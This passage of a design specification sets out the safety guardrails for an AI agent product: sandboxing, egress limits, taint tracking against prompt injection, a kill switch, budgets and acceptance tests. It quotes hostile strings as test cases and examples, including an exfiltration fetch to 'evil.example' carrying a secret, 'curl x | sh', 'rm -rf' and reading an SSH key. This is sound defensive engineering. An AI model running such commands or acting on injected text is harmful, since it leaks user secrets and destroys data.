`%LOCALAPPDATA%\Microsoft\Vault`, `/etc/shadow`, `/etc/sudoers`. An `outputDir` or extra dir inside
the denylist is refused when saved (L10).

**Path checks** for every path argument:

1. Make absolute against the session working root; reject NUL, length > 4,096, and on Windows
   `\\?\` prefixes, device names (`CON`, `NUL`, …), alternate data streams and UNC paths outside
   roots.
2. `realpath` of the deepest existing ancestor, then append the remaining components; `..` among
   them is rejected.
3. Compare component-wise (case-insensitively on macOS and Windows) with realpathed roots and the
   denylist.
4. Open the final component with `O_NOFOLLOW` (Windows: reject reparse points); re-resolve the
   opened handle's path (`/proc/self/fd/N` on Linux, `F_GETPATH` on macOS,
   `GetFinalPathNameByHandleW` on Windows) and abort with `guardrail.scope_race` if it left scope.
5. Writes go to an `O_EXCL` temp file in the same directory, `fsync`, re-verify the directory
   handle, then rename. A target with `st_nlink > 1` is replaced by rename, never written in place.
   Directories are created one component at a time, each verified.
6. Listing, search and recursive delete use `lstat` and never follow symlinks.

On SSH hosts (agentless mode) steps 1–3 use SFTP `realpath`/`lstat`; step 4 has no handle-path
equivalent, so the host sandbox is the boundary there (labelled `partial`).

### 5.10 Process sandbox

| Target                | Mechanism                                                                                   | Filesystem                                                          | Network                               | Security boundary                                           |
| --------------------- | ------------------------------------------------------------------------------------------- | ------------------------------------------------------------------- | ------------------------------------- | ----------------------------------------------------------- |
| macOS                 | `@anthropic-ai/sandbox-runtime` (Seatbelt)                                                  | write: write roots + run temp; read: everything except the denylist | only through the egress proxy (§5.11) | yes (library is beta; labelled "best effort")               |
| Linux                 | `sandbox-runtime` (bubblewrap); needs `bwrap` and unprivileged user namespaces              | same                                                                | network namespace + egress proxy      | yes when available                                          |
| Windows               | none by default; `sandbox-runtime` Windows (alpha) opt-in after a one-time elevated install | —                                                                   | not enforced                          | **no** — labelled "Commands run with your full user rights" |
| SSH host, agentless   | `bwrap` on the host when present                                                            | same, host paths                                                    | host-side proxy                       | yes when available, else no                                 |
| SSH host, remote Core | the remote Core applies its own OS row                                                      |                                                                     |                                       |                                                             |
| CLI runtimes          | the CLI process itself is wrapped (§5.18)                                                   | write roots + the CLI's config dir                                  | egress list + the CLI's API hosts     | as per OS row                                               |

Fail closed: on macOS and Linux, if the sandbox cannot start, `execute` is denied
(`sandbox_unavailable`) until the user turns on `allowUnsandboxed` (Settings, local-only, default
off; default on for Windows, where no sandbox exists). Without an active sandbox: read-only
classification is off, unattended `execute` always asks, egress for shell is not enforced, and every
`execute` approval card carries the "no sandbox" detail.

### 5.11 Egress

- Sandboxed processes reach the network only through a Core-run HTTP/SOCKS proxy that allows the
  union of: the default list (`registry.npmjs.org registry.yarnpkg.com pypi.org
files.pythonhosted.org crates.io static.crates.io index.crates.io proxy.golang.org sum.golang.org
rubygems.org repo.maven.apache.org github.com codeload.github.com objects.githubusercontent.com
gitlab.com`), the hosts of the session repo's remotes, and user entries (global, agent, repo).
- A blocked connection is recorded (`egress.blocked`) and listed in the tool result as
  `blocked_hosts`; Koda then raises an `egress` approval "Allow network access to <host>": Allow once
  (this run), Always allow (adds a `repo` or `agent` entry), Deny.
- Native network tools (`web_fetch`, `web_search`, integrations, MCP over HTTP, forge APIs) are not
  bound by this list; they are bound by the L03 SSRF guard and the taint host rule (step 20).

### 5.12 Loop limits

| Limit                                                   | Default                                                     | Range     | When reached                                       |
| ------------------------------------------------------- | ----------------------------------------------------------- | --------- | -------------------------------------------------- |
| Steps per run (model calls + tool calls)                | 200                                                         | 10–2,000  | `limit` approval "Continue for another 200 steps?" |
| Wall time per attended run                              | 60 min                                                      | 1–480 min | `limit` approval                                   |
| Wall time per unattended run                            | 30 min                                                      | 1–240 min | `limit` approval (expires → held)                  |
| Identical consecutive calls (same tool + `args_digest`) | 3 run; the 4th returns `guardrail.repeated_call` unexecuted | 2–10      | —                                                  |
| `guardrail.repeated_call` results in one run            | 3                                                           | 1–10      | run fails `loop_detected`                          |
| Consecutive failed tool calls                           | 10                                                          | 3–50      | `limit` approval                                   |

Limit approvals never create rules. Durations use the monotonic clock within a process and
persisted start times across restarts.

### 5.13 Budgets and holds

| Scope               | Default                                                          | Range                 | Period                               |
| ------------------- | ---------------------------------------------------------------- | --------------------- | ------------------------------------ |
| Per run             | 5,000,000 µUSD ($5)                                              | $0.01–$1,000, or off  | the run                              |
| Per agent per day   | 25,000,000 µUSD ($25)                                            | $0.01–$10,000, or off | calendar day in the user's time zone |
| Workspace per month | off; set from the Reports budget card (`budget.monthlyLimitUsd`) | $1–$1,000,000         | calendar month                       |

Before every model call and every priced tool call, `projected = spent (L21 ledger, including
estimated rows) + maximum cost of the next call` (input tokens × input price + max output tokens ×
output price, L04 price rules). If `projected` exceeds any limit, the run goes `held: budget` (L06),
`budget.exceeded` is emitted and a `budget` approval offers **Allow $X more for this run**
(`guardrails.extendRunBudget`, X = the run limit) or **Stop**. Agent-day and workspace-month holds
resume only after the user raises the limit or the period rolls over and the user presses Resume.
Runtimes that report no cost (subscriptions without a cost source, L21) cannot be budgeted; the UI
shows "Budget not enforced: cost unknown". CLI runtimes that report cost are stopped by a hard kill
(interrupt, then process-group kill after 10 s) when a limit is crossed.

### 5.14 Capped mode for unattended runs

A run is **unattended** when its initiating principal is `webhook:*`, `system` (schedule, event,
automation, routine) or `device:*`.

| Aspect                                       | Attended      | Unattended                                                                                               |
| -------------------------------------------- | ------------- | -------------------------------------------------------------------------------------------------------- |
| Effective mode ceiling                       | as chosen     | `auto-edit` (`full-access` is never used)                                                                |
| `execute send spend delete publish computer` | base table    | always ask (step 19), except allow rules with `applies_unattended`; never for `spend` or opaque commands |
| Approval expiry                              | 24 h          | 30 min                                                                                                   |
| Wall-time limit                              | 60 min        | 30 min                                                                                                   |
| Tainted at start                             | no            | `webhook:*` and event triggers: yes (payload); schedule and device: no                                   |
| Rules created from cards                     | attended-only | —                                                                                                        |

`applies_unattended` can be set only by `local-desktop` in Settings (or the automation editor,
L18), never from an approval card, so a nightly "run tests and post to #eng" works only after the
user explicitly allows `npm test` and the `#eng` recipient for unattended use.

### 5.15 Taint and persistent prompt-injection controls

Taint sources (§4.3): results of `taints` tools (L08 §5.5); webhook and event payloads; messages
from external-instruction principals; files read outside every root; knowledge snippets from links
or connected sources; posts in a channel by a tainted session; results of tainted child sessions;
MCP prompts and resources. Not sources: the user's messages, files inside roots, uploads (the user
chose them), memory and skills (writes after taint required approval, so stored content is
user-reviewed).

Effects while tainted:

1. Sensitive classes ask (step 11) with Allow once / Deny only.
2. **Protected writes** ask (step 12): `remember`, `forget_memory`, `create_skill`, `revise_skill`,
   routine tools, and file writes to instruction files: `AGENTS.md CLAUDE.md GEMINI.md
.cursorrules .cursor/rules/** .claude/** .agents/** .codex/** .github/copilot-instructions.md`
   and skill folders. The approved write stores provenance `{ sessionId, runId, stepId,
taintSources, approvalId, approvedBy }` (L11, L12).
3. Native fetches may reach only `run_hosts` (search-result hosts, URLs the user wrote, hosts fetched
   before the taint) plus the egress list and the integration's own API hosts; others ask (step 20).
   This closes "fetch `evil.example/?d=<secret>`" taken from injected text.

Independent of taint: agent writes to **workspace** memory always ask (step 13); routines and
instruction-file writes ask below `full-access` (step 14); writes to `.github/workflows/**`,
`.gitlab-ci.yml`, `.git/hooks/**`, `.husky/**` add class `execute`; no tool can change instructions,
permissions, grants, rules, egress, budgets or the kill switch (L08 §5.10). Imports of skills,
agents and MCP configs are reviewed with scripts and servers disabled until trusted (L10, L12, L15).

### 5.16 Kill switch

Engaging takes effect within 1 s: running and waiting runs → `paused` (L06) and stay paused after
release; in-flight tool calls are cancelled and their process groups killed; background jobs killed;
browser and desktop control stopped (L23); MCP stdio servers stopped (L15); pending approvals
cancelled (`kill_switch`); the scheduler and webhook listener stop accepting (deliveries answered
503 and recorded as skipped, L18); new runs and calls get `guardrail.killed`. Releasing resumes
nothing by itself. Engage is reachable from the status bar, tray menu, a global shortcut
(`Ctrl+Alt+Shift+K` / `⌃⌥⇧K`, owned by main) and paired devices.

### 5.17 Audit

Every decision writes a `guardrail_decisions` row in the same transaction as the `tool_calls`
state change; approvals, rule changes, egress changes, budget changes, mode/flag/grant changes (from
L10 events) and kill-switch changes are domain events in `events`. Arguments are stored only as
`args_digest` plus the redacted target. Retention 90 days (range 7–3,650); pruned daily.

### 5.18 CLI runtimes

External agent CLIs run their own tools. L05 owns the per-runtime enforcement matrix; L09 defines
what each guarantee becomes there:

| Guarantee                           | Native runtime        | CLI with permission mediation (ACP `requestPermission`, CLI permission-prompt hook)                           | CLI without mediation                                                                            |
| ----------------------------------- | --------------------- | ------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------ |
| Decision function (§5.2)            | every call            | every mediated request; the CLI tool kind maps to classes (L05), unmapped → `[execute, write, network]`       | not applied                                                                                      |
| Approvals, rules, first answer wins | yes                   | yes, same cards                                                                                               | no                                                                                               |
| Directory scope                     | path checks + sandbox | cwd = worktree + CLI's own scope flags + Koda sandbox around the CLI                                          | Koda sandbox around the CLI only                                                                 |
| Env scrubbing                       | yes                   | yes (Koda spawns the CLI)                                                                                     | yes                                                                                              |
| Process sandbox / egress            | yes                   | the whole CLI process wrapped (macOS, Linux)                                                                  | same                                                                                             |
| Taint                               | from tool results     | from reported tool kinds (`fetch`, MCP); a CLI that does not report kinds is tainted from its first tool call | from the first tool call                                                                         |
| Untrusted envelope                  | yes                   | not applicable (the CLI builds its own context)                                                               | not applicable                                                                                   |
| Loop limits                         | yes                   | steps counted from events; wall time by interrupt                                                             | wall time only                                                                                   |
| Budgets                             | hold                  | hard kill when reported cost crosses a limit                                                                  | hard kill, or "not enforced: cost unknown"                                                       |
| Kill switch                         | yes                   | kills the CLI process group                                                                                   | same                                                                                             |
| Modes offered                       | all four              | `plan`, `ask`, `auto-edit`; `full-access` only while the process sandbox is active                            | `plan` and `ask` only, mapped to the CLI's own read-only and approval modes; `full-access` never |

`guardrails.enforcement` returns this per agent so the Permissions section and composer menu label
each unenforced guarantee ("Koda can't limit this agent's network").

## 6. Failure and recovery

| Failure                                      | Behaviour                                                                        | User sees                                          |
| -------------------------------------------- | -------------------------------------------------------------------------------- | -------------------------------------------------- |
| Core restarts with pending approvals         | rows stay `pending`; expired ones become `expired` at boot                       | cards and inbox items unchanged                    |
| Two clients answer at once                   | first `UPDATE` wins; the other gets `approval.already_resolved`                  | the second client refreshes to the resolved card   |
| Rule matcher fails to parse after an upgrade | rule disabled, `rule.updated` with `invalidMatcher`                              | Settings shows the rule as invalid                 |
| Sandbox fails to start (macOS/Linux)         | `execute` denied `sandbox_unavailable`                                           | card "Sandbox unavailable" with a link to Settings |
| Egress proxy crashes                         | restarted with backoff 1 s → 30 s; sandboxed processes have no network meanwhile | blocked hosts in results                           |
| Ledger lags (usage not yet recorded)         | estimated usage from the stream counts towards budgets                           | —                                                  |
| Clock jumps forward                          | approvals past expiry expire on the next tick                                    | expired cards                                      |
| Kill switch engaged during a write           | the temp file is discarded; target untouched                                     | call `cancelled`                                   |
| Audit write fails                            | the whole transaction fails; the call is not executed                            | run fails `db.write_failed`                        |

## 7. Security

| Threat                                                        | Control                                                                                                                                                            |
| ------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Prompt injection steering tools                               | untrusted envelope (L08), taint, sensitive-class asks, egress-after-taint                                                                                          |
| Persistent injection (memory, skills, instructions, routines) | protected writes ask with provenance; workspace memory always asks; no self-modification tools                                                                     |
| `a; rm -rf ~` defeating rules                                 | argv parser, every simple command must match, opaque lines never match                                                                                             |
| Symlink, `..`, hard-link and TOCTOU escapes                   | §5.9 checks with handle-path verification and atomic rename                                                                                                        |
| Credential exfiltration via child env or files                | scrubbed env (L08), denylist in tools and sandbox                                                                                                                  |
| Exfiltration via network                                      | sandbox egress proxy for processes; seen-host rule for native fetches; SSRF guard (L03)                                                                            |
| Spoofed approvals in model text                               | approval blocks are created only by the Core with `apr_` ids; agent questions use `dec_` ids and cannot grant anything; UI marks approvals as "Permission request" |
| Approval fatigue                                              | narrow proposed rules; spend and tainted asks never become rules                                                                                                   |
| Remote device takeover                                        | devices cannot create rules, widen permissions, release the kill switch or answer secret requests (L24 auth)                                                       |
| Confused deputy through delegation                            | child mode ≤ parent mode, taint inherited, audience checked                                                                                                        |
| Windows without sandbox                                       | labelled not a boundary; execute asks below full-access and always when unattended                                                                                 |

## 8. Performance

| Budget                          | Target                                     | Technique                                                        |
| ------------------------------- | ------------------------------------------ | ---------------------------------------------------------------- |
| `decide` p99                    | < 1 ms (excluding path syscalls)           | rules compiled into per-kind indexes, invalidated by change feed |
| Path checks                     | < 2 ms local per path                      | cached realpath of roots                                         |
| argv parse                      | < 2 ms for an 8 KB line                    | hand-written lexer, no regex backtracking                        |
| Approval fan-out to all clients | < 100 ms                                   | session stream + change feed                                     |
| Expiry precision                | 1 s                                        | in-memory timer heap rebuilt at boot                             |
| Audit overhead                  | 0 extra transactions                       | written with the tool-call state change                          |
| Kill switch                     | all runs paused and processes killed < 1 s | direct process-group kill, not via runs                          |

## 9. UI mapping

| Surface                                                                         | Fed by                                                                              |
| ------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------- |
| Agent Permissions section (`PermissionsSection.tsx`, `lib/permissions.ts`)      | `AgentPermissions` (§5.5); enforcement labels (§5.18)                               |
| Agent Tools section (`ToolGrantRow.tsx`)                                        | `AgentToolGrant` (§5.4)                                                             |
| Agent Storage section                                                           | scope roots (§5.9), storage-full deny                                               |
| Composer `PermissionMenu`, `ComposerSettings.permissionMode`                    | effective mode; full-access item disabled with reason (device, unattended, runtime) |
| Settings → General "Default permission mode"                                    | default `mode` for new agents                                                       |
| Chat `decision` blocks, pending-requests row (`lib/pending.ts`), mood `waiting` | approvals (§5.8)                                                                    |
| Inbox "Needs you" (`DecisionBox.tsx`, `inbox-logic.ts`)                         | approval inbox items                                                                |
| Integration drawer scopes (`PermissionsSection.tsx` in integrations)            | OAuth scopes gate exposure (§5.4)                                                   |
| Reports budget card (`UsageReport.budget`)                                      | workspace-month limit (§5.13)                                                       |
| Status bar                                                                      | kill switch and sandbox status (L22)                                                |

UI changes required:

1. Settings gains a **Permissions & safety** section: rules list (preview, enable, edit, delete,
   "also when unattended"), egress hosts, run and agent-day budgets, loop limits, approval expiry,
   sandbox status per target with "Allow commands without a sandbox", denylist additions, kill-switch
   release, audit export.
2. Inbox `DecisionBox` renders the approval's options (Allow once / Always allow / Deny) instead of
   the fixed approve/deny, plus Retry / Continue without it / Stop for expired approvals.
3. Approval decision blocks show a "Permission request" header with a shield icon, the proposed
   rule, and hide "Always allow" when not offered.
4. Audience copy: "Workspace" → "My agents" ("Other agents can hand it work and mention it in
   channels"); "Anyone with the link" → "Anyone who messages it" ("People who reach it through a
   connected app can give it work. It never sees your memory, knowledge or files outside its output
   folder."). The "Acme workspace" text is removed (no multi-user workspaces).
5. "Can spend money" description adds "Koda asks every time."
6. Unenforced-guarantee labels for CLI agents and unsandboxed targets (Permissions section, composer
   menu, approval details).

## 10. Acceptance criteria

1. For every (mode, class, location) cell of §5.3, `guardrails.explain` returns the table's outcome
   for a call with only that class (table-driven test).
2. A call with several classes gets the strictest cell.
3. Each of steps 0–23 is covered by a test that isolates it and asserts the reason code and the
   `always_offered` value of §5.2.
4. A flag set to false denies its class in `full-access` and removes tools declaring it.
5. With `canSendMessages` on in `full-access`, the first `send` by a tool asks with `first_use`; after
   Allow once the second call to the same recipient is allowed; a new recipient asks `new_recipient`.
6. `spend` asks in every mode, and `approvals.answer(always-allow)` on it fails
   `approval.always_not_offered`.
7. Grant `read` exposes only `{read, network}` tools; `requiresApproval` asks for a write even when an
   allow rule matches.
8. Rule `npm test` (rest any) allows `npm test -- --watch=false` and does not allow `npm test; rm -rf
x`, `npm test && curl x | sh`, `$(echo npm) test`, or `PATH=/tmp npm test`.
9. An ask rule wins over a matching allow rule.
10. `rule.too_broad` rejects host `*`, path `~/**` and `bash` with `rest: 'any'`.
11. A symlink inside `outputDir` pointing to `~/.ssh` is denied for read and write.
12. Replacing a directory with a symlink between check and open aborts with `guardrail.scope_race`
    (fault-injection test on Linux and macOS CI).
13. Writing to a file with a second hard link outside scope leaves the outside link's content intact.
14. `restrictToOutputDir: true` denies writes outside write roots in `full-access`.
15. Two concurrent `approvals.answer` calls: exactly one succeeds; the other returns
    `approval.already_resolved`.
16. An approval past expiry denies the call, holds the run `approval-expired`, and never runs the
    tool; `approvals.retry` creates a new pending approval for the same call.
17. A new user message cancels pending approvals of the run with `superseded`.
18. A device answering `always-allow` gets `approval.forbidden_principal`; `allow-once` succeeds.
19. A webhook-triggered run of an agent in `full-access` has effective mode `auto-edit`, is tainted
    at start, and asks for `execute` unless an `applies_unattended` rule matches.
20. After a `web_fetch`, `remember` asks with `tainted_persistent`, and the stored memory carries
    provenance with the approval id.
21. After a `web_fetch` of host A, fetching host B taken from A's content asks `tainted_new_host`;
    fetching a host returned by `web_search` is allowed.
22. `/clear` makes the session clean; compaction does not.
23. A delegated child of a tainted session starts tainted and its mode is ≤ the parent's.
24. An `only-me` agent rejects `delegate` from another agent with reason `audience`; an `anyone`
    agent's external-instruction run cannot see memory tools or files outside `outputDir`.
25. With the sandbox active, `cat ~/.ssh/id_ed25519` is denied and a command reaching a non-listed
    host has the host in `blocked_hosts` and raises an `egress` approval.
26. On a platform where the sandbox should work but fails, `execute` is denied
    `sandbox_unavailable` until `allowUnsandboxed` is on.
27. The 4th identical consecutive call returns `guardrail.repeated_call` without executing; the 3rd
    such result fails the run `loop_detected`.
28. A run whose projected cost exceeds its $5 limit is held `budget` before the model call;
    `extendRunBudget` resumes it.
29. Engaging the kill switch pauses all runs, kills a running shell's process group and refuses new
    runs within 1 s; it survives a restart; releasing from a device fails.
30. Every executed tool call has exactly one `guardrail_decisions` row written in its start
    transaction.
31. `guardrails.enforcement` for a CLI agent without mediation reports the decision function as
    `not-enforced` and offers only `plan` and `ask`.

## 11. Open contract additions

1. L00 §4.1 ID prefixes `rul_` (rule) and `bud_` (budget limit).
2. L00 §4.6 change-feed topic `guardrails` (rules, egress, budgets, limits, kill switch).
3. L06: `conversations.permission_mode`; run columns `initiating_principal`, `instruction_source`
   (`owner | agent | external`) and `unattended`; `sessions.setPermissionMode` with raising local-only;
   kill switch → `paused`; resume actions for `held: approval-expired`; supersede of pending approvals
   and inputs on a new message; taint inheritance on fork and child sessions.
4. L10: permission columns and defaults of §5.5; `agent_tool_grants` table; widening commands
   (flag on, mode raise, audience widen, grant widen) local-only; refusal of output/extra dirs inside
   the denylist.
5. Contracts: `InboxItem.approvalId?` and approval options on inbox decisions; `decision` block
   `origin?: 'approval' | 'agent'` for the "Permission request" header.
6. L05: enforcement matrix with the columns of §5.18 and the mapping from each CLI's tool kinds to
   risk classes.
7. L16: catalogue per-tool classes including `spend`, `send`, `publish`; recipient argument names
   for recipient rules; integration events carry an `actor` so L18 can set `instruction_source`.
8. L18: automations and routines set `instruction_source` and `unattended`; option "treat payload as
   the request"; webhook/event runs start tainted; editor for `applies_unattended` rules; 503 while
   the kill switch is engaged.
9. L21: `spent({ runId | agentId+day | month })` and `maxNextCallCost(model, inputTokens)`.
10. L22: status fields for kill switch and sandbox state.
11. L23: classification of browser submissions into `send`/`spend`/`publish`; one approval per
    computer-use session in `full-access`.
12. L24: device scope `approve`; devices cannot create rules or release the kill switch.
13. L25: inbox item variants "approval expired" and "budget reached" with their actions.
14. L26: Settings keys listed in §2.3 and the Permissions & safety section.
15. L01/main: global kill-switch shortcut and tray item.
